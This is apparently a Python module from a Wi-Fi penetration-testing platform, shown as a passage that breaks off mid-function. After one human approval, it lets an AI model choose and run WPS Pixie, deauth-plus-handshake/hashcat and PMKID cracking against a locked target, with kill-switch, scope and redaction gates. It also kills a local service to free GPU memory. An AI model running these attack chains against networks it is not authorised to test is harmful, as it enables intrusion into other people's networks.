#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WiFi AI 自主循环（wifi_auto_loop.py）

人只做两件事：选定目标、批准一次。其余机器自己跑：
  发现 -> 扫描 -> AI 诊断 -> AI 选方法 -> 破解 -> 报告草稿。

依据（不另发明规则）：
  - 共用核心设计：Kill Switch 最高优先；整场批准只活在审检进程
    内存里，别的进程读不到，所以本循环要求操作者在本窗口显式
    登记注册码序号，只在本进程有效，关窗口就失效；审计七类事件
    进哈希链底账，注册码全文、口令原文永不进日志。
  - 攻击循环（attack_loop.py）：绿/黄/红三级；红灯（删除数据、
    拒绝服务、写生产数据库、留持久化后门、范围外目标）禁止执行，
    逐项批准也不行；结果只能由人在真实靶场跑完后回来填，填时
    必须写证据位置。
  - AI 调用（ai_calling.py）：诊断 / 选方法 / 写报告草稿是真问
    模型；模型不可用时诊断有规则兜底（来源标明），选方法与写
    草稿没有兜底——模型不在，方法就不选、草稿就不写。本循环
    选方法失败时不编一个方法：改走固定尝试顺序并如实记一笔。
  - WiFi 薄接入（wifi_integration.py）：会话登记、目标锁定快照、
    动作校验，校验顺序 Kill Switch -> 会话 -> 动作在列表 ->
    快照已锁定 -> 目标在快照内；快照哈希算法与共用核心完全相同。
  - PTES（ptes_kb.py）：本循环的步骤标签——登记/锁定/批准是
    ptes-1-pre 前期沟通；诊断是 ptes-2-intel 情报收集；选方法是
    ptes-3-threat 威胁建模；执行是 ptes-5-exploit 利用；报告是
    ptes-7-report 报告。利用后不做维持访问。
  - WiFi 链（vizcrack/chains.py + nic.py）：执行走仪表盘用的
    同一个 ChainRunner（select 读循环 + DEVNULL stdin + 超时
    杀进程组），同一套命令模板（reaver Pixie、握手捕获 + deauth
    + 转换 + hashcat、PMKID），同一套换信道验证（nic.switch_channel，
    验证不过不盲跑）。本模块不复制链逻辑，只按仪表盘的顺序调它。

  !!! 人批一次，机器跑全程，但门一道都不少 !!!
  每条链执行前都重新过 check_chain（急停 -> 会话 -> 快照 ->
  目标在快照内）；Kill Switch 锁定时、没有登记序号、没有一次
  批准、目标不在快照内，一律拒绝并记日志，绝不绕过。WPS -p
  永不自动（要已知 PIN，只能人输）；本循环没有 PIN 入口，
  尝试顺序里也没有 wps-pin。PIN / PSK 永不进日志、状态文件、
  证据文件：reaver 输出过红线（redact_reaver_line）再记，
  破解出的 PSK 只活在本进程内存里（self._cracked_psk），
  与仪表盘做法一致。

  !!! 停止 !!!
  一键停止只停本轮循环：先停当前链的子进程（与仪表盘
  _stop_all 同一套杀法：SIGTERM 进程组，5 秒不到再 SIGKILL），
  再在步骤之间停下，不锁 Kill Switch（急停是另一回事，另有
  Kill Switch 页签）。停止后本轮作废，换目标要结束会话、
  用新码重开一场（快照不可改，wifi_integration 的原规则）。

  !!! 演练模式 !!!
  dry_run=True 时只记计划与校验：每条尝试记一条“演练：未执行，
  未发包”，executed=False，不起子进程。环境变量
  WIFI_AUTO_DRY_RUN=1 让界面以演练模式建循环（只供测试用）。
  链模块不在场且不是演练模式时，执行按失败关闭处理：拒绝，
  不假装跑过。

存放：脚本同目录 platform-data/wifi_auto_loop_state.json（本轮状态）
      platform-data/wifi_auto_loop_log.jsonl（全部决定，哈希链）
      platform-data/evidence/WIFI-AUTO-<run>-<method>.log（每条尝试
      的红线后链输出，证据位置；无 PIN/PSK）

依赖：Python 3 标准库；同目录的 p0_kill_switch.py、
wifi_integration.py、ai_calling.py、attack_loop.py（在场时调用，
缺失时对应检查按失败关闭处理）；平台副本目录的
vizcrack/chains.py、vizcrack/nic.py（在场时执行真链）。

用法：
  python3 wifi_auto_loop.py selftest
"""

from __future__ import annotations

import glob
import hashlib
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

HERE = Path(__file__).resolve().parent
GENESIS_HASH = "0" * 64
SERIAL_RE = re.compile(r"^\d{8}-\d{4}$")
BSSID_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

# 尝试顺序：WPS Pixie 先（快，不用 PIN），再握手 + hashcat，
# 再 PMKID。WPS -p 永不在此列。
ATTEMPT_ORDER = ("wps", "handshake", "pmkid")
# AI 选的方法映射到尝试起点：scan / report 不是攻击方法，
# hashcat 须先有握手，所以从握手链开始。
METHOD_START = {
    "wps": ("wps", "handshake", "pmkid"),
    "handshake": ("handshake", "pmkid"),
    "hashcat": ("handshake", "pmkid"),
    "pmkid": ("pmkid",),
}
METHOD_NAMES = {"wps": "WPS Pixie", "handshake": "握手+hashcat",
                "pmkid": "PMKID"}
# 红灯动作（与 attack_loop.RED_ACTIONS 一致；模块缺失时用这份硬抄）。
RED_ACTIONS = {"delete_data", "denial_of_service", "write_prod_db",
               "persist_backdoor", "out_of_scope"}
RED_NAMES = {
    "delete_data": "删除数据",
    "denial_of_service": "拒绝服务",
    "write_prod_db": "写生产数据库",
    "persist_backdoor": "在目标上留持久化后门",
    "out_of_scope": "范围外目标",
}
# 步骤与 PTES 阶段（ptes_kb.py）。
STEPS = [
    ("register", "登记会话", "ptes-1-pre", "前期沟通"),
    ("lock", "锁定目标", "ptes-1-pre", "前期沟通"),
    ("approve", "一次批准", "ptes-1-pre", "前期沟通"),
    ("diagnose", "AI 诊断", "ptes-2-intel", "情报收集"),
    ("select_method", "AI 选方法", "ptes-3-threat", "威胁建模"),
    ("execute", "执行破解", "ptes-5-exploit", "利用"),
    ("report", "报告草稿", "ptes-7-report", "报告"),
]
STEP_BY_NAME = {s[0]: s for s in STEPS}
# 链超时（秒，与仪表盘 _run_wps/_run_handshake/_run_pmkid 一致）。
TIMEOUT_WPS = 900
TIMEOUT_CAPTURE = 45
TIMEOUT_DEAUTH = 30
TIMEOUT_CAPTURE2 = 30
TIMEOUT_CONVERT = 60
TIMEOUT_HASHCAT = 1800
TIMEOUT_PMKID_CAPTURE = 120
MIN_FREE_VRAM_MIB = 2048
# hashcat 跑 GPU 前要空出的显存（MiB）。教训 2026-12-01 真机首跑：
# 握手抓全了（M1-M4，.hc22000 已写），hashcat 却 rc=255，
# cuCtxCreate(): out of memory——12GB 卡上 Ollama local 占约
# 10GB，Strata 又占 10708 MiB，hashcat 一个设备都起不来。
# 所以跑 hashcat 前先停模型服务（ollama stop local + 停
# strata-host），再查 nvidia-smi 空闲显存；不够就不跑，
# 不让它白白 rc=255。Ollama 停的只是模型，下次调 /api/chat
# 时自动重载，不用重起服务；Strata 被停了要手工重起。


class WifiAutoLoopError(Exception):
    """自主循环拒绝操作。message 可直接显示给操作者。"""


def now_iso() -> str:
    return datetime.now().astimezone().isoformat(timespec="seconds")


def _canonical(obj: dict) -> bytes:
    return json.dumps(obj, ensure_ascii=False, sort_keys=True,
                      separators=(",", ":")).encode("utf-8")


def _record_hash(prev_hash: str, record: dict) -> str:
    body = {k: v for k, v in record.items() if k != "record_hash"}
    return hashlib.sha256(
        (prev_hash + "|").encode("utf-8") + _canonical(body)).hexdigest()


def _read_jsonl(path: Path) -> list[dict]:
    if not path.exists():
        return []
    return [json.loads(l) for l in path.read_text(encoding="utf-8").splitlines()
            if l.strip()]


def normalize_bssid(value: str) -> str:
    bssid = (value or "").strip().upper()
    if not BSSID_RE.match(bssid):
        raise WifiAutoLoopError(
            f"BSSID 格式不对：{value!r}，应为 AA:BB:CC:DD:EE:FF。")
    return bssid


def _load_module(name: str, filename: str, extra_dirs: tuple[Path, ...] = ()):
    """按顺序找模块文件：传入的目录 -> 本文件同目录 -> 工作区同名子目录。

    顺序教训 2026-12-01：原来是本文件同目录在先，自检在 Kali 上
    跑时，同目录的真模块（p0_kill_switch.py / ai_calling.py）抢
    在了自检假模块前面——真 Kill Switch 当时未锁定、真 Ollama
    活着，于是“急停锁定应拒”“模型不可用应兜底”4 项全 FAIL，
    而同一份自检在 VM 里（同目录没有真模块）是 45/45。
    自检只传 extra_dirs，生产调用 extra_dirs 为空，所以调换
    顺序不影响生产，只让自检真正隔离。"""
    candidates = []
    for d in extra_dirs:
        d = Path(d)
        candidates.append(d / filename if d.is_dir() else d)
    candidates.append(HERE / filename)
    candidates += [HERE.parent / "p0-kill-switch" / filename,
                   HERE.parent / "ai-calling" / filename,
                   HERE.parent / "wifi-integration" / filename,
                   HERE.parent / "attack-loop" / filename,
                   HERE.parent / "methodology-ptes" / filename]
    for path in candidates:
        if path.exists():
            try:
                spec = importlib.util.spec_from_file_location(name, path)
                module = importlib.util.module_from_spec(spec)
                sys.modules.setdefault(name, module)
                spec.loader.exec_module(module)
                return module
            except Exception:
                continue
    return None


def _load_viz_module(name: str, filename: str,
                     platform_dir: Path | None) -> object | None:
    """从平台副本 vizcrack/ 目录直载一个模块文件（chains.py / nic.py）。

    两个文件只用标准库，没有包内相对导入，可以按单文件直载，
    不必拼 vizcrack 包。平台目录用 wifi_integration 的查找顺序
    （本地副本 -> 环境变量 -> 旧位置）。"""
    dirs: list[Path] = []
    if platform_dir is not None:
        dirs.append(Path(platform_dir))
    env = os.environ.get("VIZ_PLATFORM_DIR")
    if env:
        dirs.append(Path(env).expanduser())
    dirs.append(Path("/media/data/aitools/visual-cracking-platform-v04-13"))
    dirs.append(HERE / "visual-cracking-platform-v04-13")
    for base in dirs:
        path = base / "vizcrack" / filename
        if path.exists():
            try:
                spec = importlib.util.spec_from_file_location(name, path)
                module = importlib.util.module_from_spec(spec)
                sys.modules.setdefault(name, module)
                spec.loader.exec_module(module)
                return module
            except Exception:
                continue
    return None


def _newest_cap(prefix: str) -> str | None:
    """与仪表盘 newest_cap 同规则：同前缀 -0N.cap 里最新的一个。"""
    cands = glob.glob(prefix + "-0*.cap")
    if not cands:
        return None
    return max(cands, key=lambda p: os.path.getmtime(p))


def _remove_stale_file(path: str) -> None:
    """删掉上一轮的残留输出文件：旧文件绝不能冒充本轮结果。"""
    try:
        if os.path.exists(path):
            os.remove(path)
    except OSError:
        pass
class WifiAutoLoop:
    """WiFi AI 自主循环：一轮一个目标，人选定、人批一次，机器跑完。

    runner_factory / task_sink / parallel / scope_check 只供界面
    与自检注入：runner_factory 造 ChainRunner（默认用平台副本的
    真 ChainRunner）；task_sink 是仪表盘的 TaskStore（任务进同一
    个任务队列，不另建）；parallel 是仪表盘的 ParallelRunner
    （一键停止连机器的链一起杀）；scope_check 是仪表盘的
    Scope.check（第二道范围门）。缺省时对应功能降级为“没有”，
    不假装有。
    """

    def __init__(self, data_dir: Path | None = None, *,
                 platform_dir: str | Path | None = None,
                 module_dirs: tuple[Path, ...] = (),
                 dry_run: bool = False,
                 runner_factory=None, task_sink=None, parallel=None,
                 scope_check=None,
                 ai_obj=None, wifi_obj=None,
                 chains_mod=None, nic_mod=None) -> None:
        self.dir = Path(data_dir) if data_dir else HERE / "platform-data"
        self.state_path = self.dir / "wifi_auto_loop_state.json"
        self.log_path = self.dir / "wifi_auto_loop_log.jsonl"
        self.evidence_dir = self.dir / "evidence"
        self._platform_dir = (Path(platform_dir) if platform_dir else None)
        self._module_dirs = module_dirs
        self.dry_run = bool(dry_run)
        self._runner_factory = runner_factory
        self._task_sink = task_sink
        self._parallel = parallel
        self._scope_check = scope_check
        self._ai_obj = ai_obj
        self._wifi_obj = wifi_obj
        self._chains_mod = chains_mod
        self._nic_mod = nic_mod
        self._kill_switch_mod = None
        self._attack_mod = None
        self._run_id = f"{int(time.time())}"
        self._session: dict | None = None
        self._stop = threading.Event()
        self._runner = None  # 当前在跑的 ChainRunner（停止时杀它）
        self._runner_lock = threading.Lock()
        self._cracked_psk: str | None = None  # 只活内存，永不落盘
        self.state: dict = self._load_state()

    # -- 模块加载 ---------------------------------------------------------
    def _kill_switch(self):
        if self._kill_switch_mod is None:
            self._kill_switch_mod = _load_module(
                "p0_kill_switch", "p0_kill_switch.py", self._module_dirs)
        return self._kill_switch_mod

    def _attack(self):
        if self._attack_mod is None:
            self._attack_mod = _load_module(
                "attack_loop", "attack_loop.py", self._module_dirs)
        return self._attack_mod

    def _red_actions(self) -> set[str]:
        mod = self._attack()
        if mod is not None and hasattr(mod, "RED_ACTIONS"):
            return set(mod.RED_ACTIONS)
        return set(RED_ACTIONS)

    def _ai(self):
        if self._ai_obj is None:
            mod = _load_module("ai_calling", "ai_calling.py",
                               self._module_dirs)
            if mod is None:
                raise WifiAutoLoopError(
                    "同目录没有 ai_calling.py，AI 诊断/选方法做不了，"
                    "按失败关闭处理。")
            self._ai_obj = mod.AICalling(self.dir,
                                         module_dirs=self._module_dirs)
        return self._ai_obj

    def _wifi(self):
        if self._wifi_obj is None:
            mod = _load_module("wifi_integration", "wifi_integration.py",
                               self._module_dirs)
            if mod is None:
                raise WifiAutoLoopError(
                    "同目录没有 wifi_integration.py，目标锁定/动作校验"
                    "做不了，按失败关闭处理。")
            self._wifi_obj = mod.WifiIntegration(
                self.dir, platform_dir=self._platform_dir,
                module_dirs=self._module_dirs)
        return self._wifi_obj

    def _chains(self):
        if self._chains_mod is None:
            self._chains_mod = _load_viz_module(
                "viz_chains", "chains.py", self._platform_dir)
        return self._chains_mod

    def _nic(self):
        if self._nic_mod is None:
            self._nic_mod = _load_viz_module(
                "viz_nic", "nic.py", self._platform_dir)
        return self._nic_mod

    # -- 状态与日志 ---------------------------------------------------------
    def _load_state(self) -> dict:
        if not self.state_path.exists():
            return self._fresh_state()
        try:
            data = json.loads(self.state_path.read_text(encoding="utf-8"))
        except Exception:
            return self._fresh_state()
        return data if isinstance(data, dict) and "step" in data \
            else self._fresh_state()

    def _fresh_state(self) -> dict:
        return {"run_id": self._run_id, "step": "idle", "status": "未开始",
                "serial": "", "target": None, "snapshot_hash": "",
                "approved": None, "method": "", "attempts": [],
                "findings": [], "excluded": [], "report": None}

    def _save_state(self) -> None:
        self.dir.mkdir(parents=True, exist_ok=True)
        tmp = self.state_path.with_suffix(".tmp")
        tmp.write_text(json.dumps(self.state, ensure_ascii=False, indent=2),
                       encoding="utf-8")
        tmp.replace(self.state_path)

    def _append_log(self, event: str, **fields) -> dict:
        records = _read_jsonl(self.log_path)
        prev = records[-1]["record_hash"] if records else GENESIS_HASH
        record = {"seq": len(records) + 1, "prev_hash": prev,
                  "event": event, "time": now_iso(),
                  "run_id": self._run_id, **fields}
        record["record_hash"] = _record_hash(prev, record)
        self.dir.mkdir(parents=True, exist_ok=True)
        with open(self.log_path, "a", encoding="utf-8") as fh:
            fh.write(json.dumps(record, ensure_ascii=False, sort_keys=True)
                     + "\n")
            fh.flush()
            os.fsync(fh.fileno())
        return record

    def log_records(self) -> list[dict]:
        return _read_jsonl(self.log_path)

    def verify_log(self) -> str | None:
        prev = GENESIS_HASH
        for idx, rec in enumerate(self.log_records(), start=1):
            if rec.get("seq") != idx or rec.get("prev_hash") != prev \
                    or rec.get("record_hash") != _record_hash(prev, rec):
                return f"第 {idx} 条链断。"
            prev = rec["record_hash"]
        return None

    def _set_step(self, name: str, status: str = "") -> None:
        self.state["step"] = name
        if status:
            self.state["status"] = status
        self._save_state()

    # -- 停止 ---------------------------------------------------------------
    def request_stop(self, actor: str = "") -> dict:
        """一键停止本轮：先杀当前链，再在步骤之间停下。不锁急停。"""
        self._stop.set()
        with self._runner_lock:
            runner = self._runner
        if runner is not None:
            try:
                runner.stop()
            except Exception:
                pass
        if self._parallel is not None:
            try:
                self._parallel.stop_all()
            except Exception:
                pass
        self._append_log("stop_requested", actor=actor or "operator",
                         step=self.state.get("step", ""))
        self._set_step(self.state.get("step", ""), "已停止")
        return {"stopped": True, "step": self.state.get("step", "")}

    def stop_requested(self) -> bool:
        return self._stop.is_set()

    # -- 门 -------------------------------------------------------------------
    def _require_not_locked(self) -> None:
        mod = self._kill_switch()
        if mod is None:
            raise WifiAutoLoopError(
                "同目录没有 p0_kill_switch.py，急停状态查不到，"
                "按失败关闭处理：拒绝执行。")
        try:
            mod.KillSwitch(self.dir).require_not_locked()
        except Exception as exc:
            raise WifiAutoLoopError(str(exc)) from exc

    def _require_session(self) -> None:
        if not self._session:
            raise WifiAutoLoopError(
                "本次会话没有登记已批准：先登记注册码序号（共用核心"
                "的整场批准只活在审检进程内存里，这里读不到，须由"
                "操作者显式登记）。")

    def _require_locked_target(self) -> dict:
        target = self.state.get("target")
        if not target or not self.state.get("snapshot_hash"):
            raise WifiAutoLoopError("目标未锁定：先选定目标并锁定快照。")
        return target

    def _require_approved(self) -> None:
        if not self.state.get("approved"):
            raise WifiAutoLoopError(
                "本场没有一次批准：先点“一次批准”，批完整场再跑。")

    def _gate_red(self, action_kind: str) -> None:
        """红灯动作在立项处就拒绝，逐项批准也不行。"""
        red = self._red_actions()
        if action_kind in red:
            self._append_log("refuse", action_kind=action_kind,
                             reason=f"红灯动作禁止执行："
                                    f"{RED_NAMES.get(action_kind, action_kind)}")
            raise WifiAutoLoopError(
                f"红灯动作禁止执行：{RED_NAMES.get(action_kind, action_kind)}，"
                "逐项批准也不行。")

    def _check_chain(self, action: str) -> None:
        """每条链执行前重过一次 check_chain；不过即拒绝。"""
        target = self._require_locked_target()
        self._require_not_locked()
        self._require_session()
        wifi = self._wifi()
        ok, reason = wifi.check_chain(action, target["bssid"])
        if not ok:
            raise WifiAutoLoopError(f"动作校验被拒：{reason}")

    # -- 登记 / 锁定 / 批准 -----------------------------------------------------
    def register(self, serial: str, actor: str = "") -> dict:
        serial = (serial or "").strip()
        if not SERIAL_RE.match(serial):
            raise WifiAutoLoopError(
                f"注册码序号格式不对：{serial!r}，应如 20261129-0001。")
        self._session = {"serial": serial, "actor": actor or "operator",
                         "approved_at": now_iso()}
        self.state["serial"] = serial
        self._set_step("register", "已登记会话")
        self._append_log("session_approved", serial=serial,
                         actor=self._session["actor"])
        # 同步给 AI 调用与 WiFi 校验（同一进程内）。
        try:
            self._ai().set_session_approved(serial, actor or "operator")
        except Exception:
            pass
        try:
            self._wifi().set_session_approved(serial, actor or "operator")
        except Exception:
            pass
        return dict(self._session)

    def lock_target(self, bssid: str, ssid: str = "",
                    channel: int | str | None = None) -> dict:
        """人选定一个目标，锁定快照。本轮只动这一个目标。"""
        self._require_not_locked()
        self._require_session()
        if self.state.get("snapshot_hash"):
            raise WifiAutoLoopError(
                "本场目标已锁定，快照不可改。换目标要结束会话、"
                "用新码重开一场。")
        target_bssid = normalize_bssid(bssid)
        try:
            ch = int(channel) if channel not in (None, "") else None
        except (TypeError, ValueError):
            raise WifiAutoLoopError(f"信道不对：{channel!r}。")
        if ch is not None and ch < 1:
            raise WifiAutoLoopError(f"信道不对：{ch}。")
        # 第二道范围门（仪表盘在场时）：Scope 白名单再验一次。
        if self._scope_check is not None:
            try:
                ok, reason = self._scope_check(ssid.strip(), target_bssid)
            except Exception as exc:
                raise WifiAutoLoopError(
                    f"仪表盘范围校验出错，按失败关闭处理：{exc}") from exc
            if not ok:
                self._append_log("refuse", action="lock",
                                 bssid=target_bssid,
                                 reason=f"仪表盘范围校验被拒：{reason}")
                raise WifiAutoLoopError(f"仪表盘范围校验被拒：{reason}")
        wifi = self._wifi()
        snap = wifi.lock_target(target_bssid, ssid.strip(), ch)
        self.state["target"] = {"bssid": target_bssid,
                                "ssid": ssid.strip(), "channel": ch}
        self.state["snapshot_hash"] = snap["snapshot_hash"]
        self._set_step("lock", "目标已锁定")
        self._append_log("lock", serial=self.state["serial"],
                         snapshot_hash=snap["snapshot_hash"],
                         bssid=target_bssid, ssid=ssid.strip(),
                         channel=ch)
        return snap

    def approve(self, actor: str = "") -> dict:
        """一次批准，管整场。这是本轮唯一的人工门。"""
        self._require_not_locked()
        self._require_session()
        target = self._require_locked_target()
        approval = {"actor": actor or "operator",
                    "serial": self.state["serial"],
                    "bssid": target["bssid"], "ssid": target["ssid"],
                    "approved_at": now_iso()}
        self.state["approved"] = approval
        self._set_step("approve", "已批准一次")
        self._append_log("approve", **{k: v for k, v in approval.items()})
        return approval

    def reset(self) -> dict:
        """清掉本轮内存状态（快照本身在 wifi_integration 的状态文件
        里，按原规则：换目标要结束会话、用新码重开一场）。"""
        self._stop.clear()
        self._cracked_psk = None
        self._run_id = f"{int(time.time())}"
        self.state = self._fresh_state()
        self._save_state()
        return {"reset": True}
    # -- AI 步骤 ---------------------------------------------------------------
    def diagnose(self, state: dict | None = None) -> dict:
        """AI 诊断：真问模型；模型不在用规则兜底（来源标明），
        兜底仍给出下一步，循环继续。"""
        self._require_approved()
        self._set_step("diagnose", "AI 诊断中")
        ai = self._ai()
        target = self._require_locked_target()
        live = dict(state or {})
        live.setdefault("aps", 1)
        live.setdefault("wifi", "已找到" if self._chains() is not None
                        else "链模块不在场")
        res = ai.diagnose(live)
        self.state["diagnosis"] = {"source": res.get("source", ""),
                                   "text": res.get("text", "")}
        self._save_state()
        self._append_log("diagnose", source=res.get("source", ""),
                         target=target["bssid"],
                         note=res.get("note", ""))
        return res

    def select_method(self) -> dict:
        """AI 选方法：知识库先行，模型在允许列表里选。模型不可用
        就不选——不编方法，改走固定尝试顺序并如实记一笔。"""
        self._require_approved()
        self._set_step("select_method", "AI 选方法中")
        ai = self._ai()
        target = self._require_locked_target()
        query = f"{target['ssid'] or target['bssid']} WPS"
        res = ai.select_method(query)
        method = res.get("method")
        if res.get("ok") and method in METHOD_START:
            order = METHOD_START[method]
            note = ""
        else:
            order = ATTEMPT_ORDER
            note = (res.get("note") or "模型没在允许列表里选方法")
            self._append_log("select_method_fallback", target=target["bssid"],
                             ai_method=method or "", note=note,
                             order=list(order))
        self.state["method"] = method or ""
        self.state["attempt_order"] = list(order)
        self._save_state()
        self._append_log("select_method", target=target["bssid"],
                         kb_hits=len(res.get("kb_hits") or []),
                         ai_method=method or "",
                         source=res.get("source", ""),
                         order=list(order), note=note)
        return {"method": method, "order": list(order),
                "kb_hits": res.get("kb_hits") or [],
                "source": res.get("source", ""), "note": note,
                "text": res.get("text", "")}

    # -- 执行 -------------------------------------------------------------------
    def _evidence_path(self, method: str) -> Path:
        self.evidence_dir.mkdir(parents=True, exist_ok=True)
        return self.evidence_dir / f"WIFI-AUTO-{self._run_id}-{method}.log"

    def _new_runner(self, log_path: Path):
        """造一个 ChainRunner：输出先过红线再写证据文件（无 PIN/PSK）。"""
        chains = self._chains()
        if chains is None:
            return None

        def log_cb(line: str) -> None:
            redacted = _redact_chain_line(line, chains)
            with open(log_path, "a", encoding="utf-8") as fh:
                fh.write(redacted + "\n")

        runner = chains.ChainRunner(log_cb=log_cb)
        return runner

    def _record_attempt(self, method: str, *, executed: bool,
                        success: bool, reason: str,
                        evidence: str = "", task_id=None) -> dict:
        attempt = {"method": method, "method_name": METHOD_NAMES[method],
                   "executed": executed, "success": success,
                   "reason": reason, "evidence_location": evidence,
                   "task_id": task_id, "at": now_iso()}
        self.state["attempts"].append(attempt)
        self._save_state()
        self._append_log("attempt", method=method, executed=executed,
                         success=success, reason=reason,
                         evidence_location=evidence)
        return attempt

    def _task_create(self, method: str) -> int | None:
        """任务进仪表盘同一个任务队列（在场时）；不在场就不建。"""
        if self._task_sink is None:
            return None
        target = self._require_locked_target()
        try:
            return self._task_sink.create_task(
                target["ssid"], target["bssid"],
                str(target["channel"]), METHOD_NAMES[method])
        except Exception:
            return None

    def _task_transition(self, tid, status: str, **kw) -> None:
        if self._task_sink is None or tid is None:
            return
        try:
            self._task_sink.transition(tid, status, **kw)
        except Exception:
            pass

    def _switch_channel(self) -> tuple[bool, str]:
        """换信道：验证不过不盲跑（与仪表盘同一条规则）。"""
        target = self._require_locked_target()
        nic = self._nic()
        if nic is None:
            return False, "nic 模块不在场，换信道做不了"
        try:
            ch = int(target["channel"])
        except (TypeError, ValueError):
            return False, f"目标信道不对：{target['channel']!r}"
        ok, reason = nic.switch_channel(ch, "wlan1mon", "wlan1")
        self._append_log("switch_channel", channel=ch, ok=ok,
                         reason=reason)
        return ok, reason

    def _free_gpu_for_hashcat(self) -> tuple[bool, str]:
        """跑 hashcat 前腾显存：停 Ollama 模型 + 停 Strata，再查空闲。

        全部 best-effort：哪个工具不在场就跳过那一步，不因此
        拒绝；只有 nvidia-smi 在场且空闲显存明确不足时才拒绝，
        免得 hashcat 白白 rc=255。返回 (ok, 说明)，记一笔日志。
        演练模式不调这个函数（execute 里干脆不走到链）。
        """
        stopped_ollama = False
        stopped_strata = False
        try:
            r = subprocess.run(
                ["ollama", "stop", "local"], timeout=30,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            stopped_ollama = r.returncode == 0
        except Exception:
            pass
        try:
            r = subprocess.run(
                ["pkill", "-x", "strata-host"], timeout=10,
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            stopped_strata = r.returncode == 0
        except Exception:
            pass
        free_mib = None
        try:
            r = subprocess.run(
                ["nvidia-smi", "--query-gpu=memory.free",
                 "--format=csv,noheader,nounits"],
                timeout=15, capture_output=True, text=True)
            if r.returncode == 0:
                free_mib = int(r.stdout.strip().splitlines()[0])
        except Exception:
            free_mib = None
        self._append_log("gpu_free", stopped_ollama=stopped_ollama,
                         stopped_strata=stopped_strata,
                         free_mib=free_mib)
        if free_mib is not None and free_mib < MIN_FREE_VRAM_MIB:
            return False, (
                f"显存空闲只有 {free_mib} MiB（要 {MIN_FREE_VRAM_MIB}），"
                "模型服务没放干净，hashcat 不跑，免得 rc=255")
        note = "显存已腾"
        if free_mib is not None:
            note += f"（空闲 {free_mib} MiB）"
        if stopped_strata:
            note += "；Strata 已停，需手工重起"
        return True, note

    def _run_hashcat(self, tid, hc22000: str, runner, label: str) -> tuple[bool, str]:
        """与仪表盘 _run_hashcat 同一套判定：词表缺失先停；
        破解看 Recovered / 破解行 / Status Cracked；超时、非零 rc、
        穷举分开记。PSK 只活内存，不进日志与状态。
        跑之前先腾显存（2026-12-01 真机教训：不腾就 rc=255）。"""
        chains = self._chains()
        if not os.path.exists(chains.WORDLIST):
            return False, "词表缺失：~/sage.policy.txt 不存在，无法跑 hashcat"
        ok, note = self._free_gpu_for_hashcat()
        if not ok:
            return False, note
        res = runner.run(chains.hashcat_command(hc22000),
                         timeout_s=TIMEOUT_HASHCAT,
                         parser=chains.parse_hashcat_line)
        parsed = res["parsed"]
        recovered = parsed.get("recovered") or (0, 0)
        cracked = (bool(parsed.get("psk")) or recovered[0] > 0
                   or parsed.get("status") == "Cracked")
        if cracked:
            psk = parsed.get("psk")
            if not psk:
                try:
                    show = chains.ChainRunner(log_cb=lambda line: None)
                    show_res = show.run(
                        chains.hashcat_show_command(hc22000),
                        timeout_s=60, parser=chains.parse_hashcat_line)
                    psk = show_res["parsed"].get("psk")
                except Exception:
                    pass
            if psk:
                self._cracked_psk = psk
            if tid is not None:
                try:
                    self._task_sink.update_progress(tid, progress=100.0)
                except Exception:
                    pass
            return True, f"{label} 已破解：PSK 仅内存可见"
        if res["timed_out"]:
            return False, f"{label} 超时被停止"
        rc = res.get("rc")
        if rc is not None and rc != 0:
            return False, f"{label} 失败（rc={rc}）：看证据日志"
        if parsed.get("exhausted"):
            return False, "密码不在 sage.policy.txt：不要重跑 rockyou"
        return False, f"{label} 未破解：看证据日志"

    def _attempt_wps(self, tid) -> tuple[bool, str, str]:
        """WPS Pixie：reaver -K 1。PIN/PSK 过红线，不记日志。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("wps")
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            res = runner.run(
                chains.wps_command(target["bssid"], str(target["channel"]),
                                   iface="wlan1mon"),
                timeout_s=TIMEOUT_WPS, parser=chains.parse_reaver_line)
        finally:
            with self._runner_lock:
                self._runner = None
            if self._parallel is not None and tid is not None:
                try:
                    self._parallel.unregister(tid)
                except Exception:
                    pass
        parsed = res["parsed"]
        if parsed.get("pin") and parsed.get("psk"):
            self._cracked_psk = parsed["psk"]
            return True, "WPS 已破解（PIN: ***）", str(ev)
        if parsed.get("locked_hint"):
            return False, "WPS 已锁定：改走握手 + hashcat", str(ev)
        if res["timed_out"]:
            return False, "WPS 超时被停止", str(ev)
        return False, "WPS 未破解：看证据日志", str(ev)

    def _attempt_handshake(self, tid) -> tuple[bool, str, str]:
        """握手 + hashcat：抓包 -> deauth -> 再抓 -> 转换 -> 校验 -> hashcat。"""
        chains = self._chains()
        target = self._require_locked_target()
        ev = self._evidence_path("handshake")
        runner = self._new_runner(ev)
        with self._runner_lock:
            self._runner = runner
        if self._parallel is not None and tid is not None:
            try:
                self._parallel.register(tid, runner)
            except Exception:
                pass
        try:
            prefix = str(self.evidence_dir / f"WIFI-AUTO-{self._run_id}-hs")
            runner.run(chains.handshake_capture_command(
                str(target["channel"]), prefix, iface="wlan1mon"),
                timeout_s=TIMEOUT_CAPTURE)
            if self._stop.is_set():
                return False, "已停止：握手捕获后停下", str(ev)
            runner.run(chains.deauth_command(target["bssid"],
                                            iface="wlan1mon"),
                       timeout_s=TIMEOUT_DEAUTH)
            if self._stop.is_set():
                return False, "已停止：deauth 后停下", str(ev)
            post_prefix = prefix + "-post"
            runner.run(chains.handshake_capture_command(
                str(target["channel"]), post_prefix, iface="wlan1mon"),
                timeout_s=TIMEOUT_CAPTURE2)
            cap = _newest_cap(post_prefix) or _newest_cap(prefix)
            hc22000 = prefix + ".hc22000"
            _remove_stale_file(hc22000)
            if not cap:
                return False, "未抓到握手：确认客户端在线且有流量", str(ev)
            if tid is not None:
                try:
                    self._task_sink.update_progress(tid, handshake_file=cap)
                except Exception:
                    pass
            if not shutil.which("hcxpcapngtool"):
                return False, "未装 hcxpcapngtool：无法把 .cap 转 .hc22000", str(ev)
            conv = runner.run(
                chains.hcxpcapngtool_convert_command(cap, hc22000),
                timeout_s=TIMEOUT_CONVERT)
            if conv["timed_out"]:
                return False, "转换超时被停止：.cap 转 .hc22000 未完成", str(ev)
